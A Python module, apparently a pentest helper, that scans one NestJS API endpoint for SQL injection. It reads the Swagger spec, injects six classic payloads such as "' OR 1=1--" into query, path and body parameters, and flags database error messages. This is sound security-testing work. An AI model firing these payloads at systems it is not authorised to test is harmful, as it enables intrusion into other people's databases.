import requests
from typing import List, Dict

SQLI_PAYLOADS = [
    "' OR 1=1--",
    "' OR 'a'='a",
    "\" OR \"x\"=\"x",
    "1' AND 1=1--",
    "1' AND 1=2--",
    " OR NOT 5*4=21--",
]

ERR_INDICATORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "sqlite error",
    "pg_query",
    "ora-"
]


def _detect(resp_text: str) -> bool:
    return any(i in resp_text.lower() for i in ERR_INDICATORS)


def test_service(base_url: str, token: str, service: Dict[str, str]) -> List[Dict]:
    """Prueba UN servicio (path+method) y devuelve lista de hallazgos."""
    findings = []
    path = service["path"]
    method = service["method"]

    # Obtener spec (solo la usamos para sacar parámetros)
    swagger_url = f"{base_url}/api-json"  # NestJS default
    try:
        spec = requests.get(swagger_url, timeout=10).json()
    except Exception:
        return findings  # no podemos continuar

    if "paths" not in spec:
        return findings  # spec invalido

    params = []
    path_spec = spec["paths"].get(path, {}).get(method.lower(), {})
    for p in path_spec.get("parameters", []):
        params.append({"name": p["name"], "in": p["in"]})

    for p in params:
        for pl in SQLI_PAYLOADS:
            try:
                hdr = {"Authorization": f"Bearer {token}"}
                if p["in"] == "query":
                    r = requests.request(
                        method,
                        f"{base_url}{path}",
                        headers=hdr,
                        params={p["name"]: pl},
                        timeout=10
                    )
                elif p["in"] == "path":
                    r = requests.request(
                        method,
                        f"{base_url}{path.replace('{' + p['name'] + '}', pl)}",
                        headers=hdr,
                        timeout=10
                    )
                elif p["in"] == "body":
                    r = requests.request(
                        method,
                        f"{base_url}{path}",
                        headers=hdr,
                        json={p["name"]: pl},
                        timeout=10
                    )
                else:
                    continue
                if _detect(r.text):
                    findings.append({
                        "path": path,
                        "method": method,
                        "parameter": p["name"],
                        "payload": pl
                    })
            except Exception:
                pass
    return findings